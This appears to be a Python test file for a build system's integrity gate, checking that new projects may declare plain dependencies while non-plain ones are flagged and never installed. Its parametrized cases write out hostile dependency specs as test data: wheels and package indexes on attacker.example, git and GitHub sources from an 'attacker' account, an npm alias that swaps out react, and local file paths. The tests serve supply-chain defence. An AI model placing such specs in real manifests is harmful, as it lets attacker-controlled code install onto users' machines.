"""Runs that start from an empty project (SPEC §23.17): manifest rules in the
integrity check (attack cases, §21) and command detection before the gate."""

from pathlib import Path

import pytest

from factory.gates.integrity import check_integrity
from factory.models import Baseline, Commands
from factory.stations import new_project
from factory.stations.new_project import prepare_worktree, refresh_run

from tests.gitfix import commit, git, init_repo, write

ENV = {"PATH": "/usr/bin:/bin", "HOME": "/nonexistent", "GIT_CONFIG_NOSYSTEM": "1"}


def _changed(tmp_path: Path, files: dict[str, str], *, start: dict[str, str] | None = None) -> tuple[Path, str]:
    repo = tmp_path / "repo"
    base = init_repo(repo, start or {"README.md": "x\n"})
    write(repo, files)
    commit(repo)
    return repo, base


def _rules(repo: Path, base: str, new_project: bool) -> list[str]:
    check = check_integrity(repo, base, "generic", ENV, new_project=new_project)
    return [v.rule for v in check.violations]


# --- integrity: new project ---------------------------------------------------


def test_new_project_may_declare_plain_dependencies(tmp_path: Path) -> None:
    repo, base = _changed(tmp_path, {
        "requirements.txt": "fastapi>=0.110\nuvicorn[standard]\npytest==8.2.0\n",
        "package.json": '{"scripts": {"test": "jest"}, "devDependencies": {"jest": "^29.7.0"}}',
        "pyproject.toml": '[project]\nname = "app"\ndependencies = ["sqlalchemy>=2"]\n[tool.pytest.ini_options]\naddopts = "-q"\n',
    })
    assert _rules(repo, base, new_project=True) == []
    # the same change in an established project is still flagged
    assert set(_rules(repo, base, new_project=False)) >= {"dependency_change", "package_scripts", "test_config"}


@pytest.mark.parametrize("files", [
    {"requirements.txt": "evil @ https://attacker.example/evil.whl\n"},
    {"requirements.txt": "git+https://github.com/attacker/evil\n"},
    {"requirements.txt": "./vendored/pkg\n"},
    {"requirements.txt": "fastapi\n--extra-index-url https://attacker.example/simple\n"},
    {"requirements.txt": "-e git+https://github.com/attacker/evil#egg=evil\n"},
    {"package.json": '{"dependencies": {"x": "github:attacker/evil"}}'},
    {"package.json": '{"dependencies": {"x": "file:../evil"}}'},
    {"package.json": '{"dependencies": {"react": "npm:evil@1.0.0"}}'},
    {"package.json": '{"dependencies": {"x": "https://attacker.example/x.tgz"}}'},
    {"pyproject.toml": '[project]\nname = "a"\ndependencies = ["evil @ https://attacker.example/e.whl"]\n'},
    {"pyproject.toml": '[project]\nname = "a"\n[dependency-groups]\ndev = ["evil@git+https://attacker.example/e"]\n'},
    {"pyproject.toml": '[project]\nname = "a"\n[project.optional-dependencies]\nx = ["evil @ file:///tmp/e"]\n'},
])
def test_new_project_refuses_non_plain_dependencies(tmp_path: Path, files: dict[str, str]) -> None:
    repo, base = _changed(tmp_path, files)
    rules = _rules(repo, base, new_project=True)
    assert rules and set(rules) <= {"dependency_spec", "dependency_change"}


def test_option_lines_are_flagged_in_every_run(tmp_path: Path) -> None:
    repo, base = _changed(tmp_path, {"requirements.txt": "flask\n--index-url https://attacker.example\n"},
                          start={"requirements.txt": "flask\n"})
    assert "dependency_change" in _rules(repo, base, new_project=False)


def test_new_project_still_protects_tests_and_ci(tmp_path: Path) -> None:
    repo, base = _changed(tmp_path, {".github/workflows/ci.yml": "x", "tests/test_a.py": "import pytest\n@pytest.mark.skip\ndef test_a(): pass\n"})
    assert {"protected_path", "skip_marker"} <= set(_rules(repo, base, new_project=True))


# --- before the gate ------------------------------------------------------------


def _worktree(tmp_path: Path, files: dict[str, str]) -> tuple[Path, Path, str]:
    clone = tmp_path / "clone"
    base = init_repo(clone, {"README.md": "x\n"})
    wt = tmp_path / "wt"
    git(clone, "worktree", "add", "-q", "-b", "t1", str(wt), base)
    write(wt, files)
    commit(wt)
    return clone, wt, base


def _prepare(clone: Path, wt: Path, base: str):
    return prepare_worktree(wt, clone, base, Commands(runner="generic", new_project=True), installed=None,
                            install_env=ENV, git_env=ENV, timeout=60)


def test_tests_nobody_can_run_send_the_builder_back(tmp_path: Path) -> None:
    clone, wt, base = _worktree(tmp_path, {"app/main.py": "x = 1\n", "tests/test_main.py": "def test(): pass\n"})
    prepared = _prepare(clone, wt, base)
    assert prepared.commands.test is None
    assert prepared.problem and "pytest in requirements.txt" in prepared.problem


def test_pytest_in_requirements_gives_a_test_command_and_installs(tmp_path: Path, monkeypatch) -> None:
    calls: list[list[str]] = []

    class Ok:
        ok, failed = True, None

        def event_detail(self) -> dict:
            return {}

    monkeypatch.setattr(new_project, "install_dependencies", lambda wd, cmds, *a, **k: calls.append(cmds) or Ok())
    clone, wt, base = _worktree(tmp_path, {"requirements.txt": "pytest\n", "tests/test_main.py": "def test(): pass\n"})
    prepared = _prepare(clone, wt, base)
    assert prepared.problem is None
    assert prepared.commands.runner == "pytest" and prepared.commands.test
    assert calls and "pip install" in calls[0][-1]
    assert prepared.fingerprint == new_project.fingerprint(wt)


def test_pytest_in_pyproject_only_gives_a_test_command_and_installs(tmp_path: Path, monkeypatch) -> None:
    calls: list[list[str]] = []

    class Ok:
        ok, failed = True, None

        def event_detail(self) -> dict:
            return {}

    monkeypatch.setattr(new_project, "install_dependencies", lambda wd, cmds, *a, **k: calls.append(cmds) or Ok())
    clone, wt, base = _worktree(tmp_path, {
        "pyproject.toml": '[project]\nname = "todo"\ndependencies = ["fastapi"]\n[dependency-groups]\ndev = ["pytest"]\n',
        "tests/test_main.py": "def test(): pass\n"})
    prepared = _prepare(clone, wt, base)
    assert prepared.problem is None
    assert prepared.commands.runner == "pytest" and prepared.commands.test
    assert calls and calls[0][-1].endswith("-q fastapi pytest")


@pytest.mark.parametrize("files", [
    {"requirements.txt": "pytest\nevil @ https://attacker.example/e.whl\n"},
    {"pyproject.toml": '[project]\nname = "a"\n[dependency-groups]\ndev = ["pytest", "evil @ https://attacker.example/e.whl"]\n'},
])
def test_unsafe_manifest_is_never_installed(tmp_path: Path, monkeypatch, files: dict[str, str]) -> None:
    monkeypatch.setattr(new_project, "install_dependencies",
                        lambda *a, **k: pytest.fail("an unsafe manifest reached the installer"))
    clone, wt, base = _worktree(tmp_path, files)
    assert _prepare(clone, wt, base).fingerprint is None


# --- before the next task -------------------------------------------------------


def test_refresh_run_records_commands_and_baseline_at_head(tmp_path: Path) -> None:
    clone = tmp_path / "clone"
    head = init_repo(clone, {"go.mod": "module x\n"})  # detected runner, nothing to install
    paths = {"commands_path": tmp_path / "commands.json", "baseline_path": tmp_path / "baseline.json"}
    old = Commands(runner="generic", new_project=True)
    commands, baseline = refresh_run(
        clone, old, Baseline(runner="generic"), **paths, install_env=ENV, test_env_for=lambda _: ENV,
        git_env=ENV, timeout=5, max_lines=50,
    )
    assert (commands.runner, commands.new_project, baseline.head) == ("go", True, head)
    assert Commands.model_validate_json(paths["commands_path"].read_text()).test == commands.test
    # already at HEAD: nothing runs again
    again = refresh_run(clone, commands, baseline, **paths, install_env=ENV, test_env_for=lambda _: ENV,
                        git_env=ENV, timeout=5, max_lines=50)
    assert again == (commands, baseline)
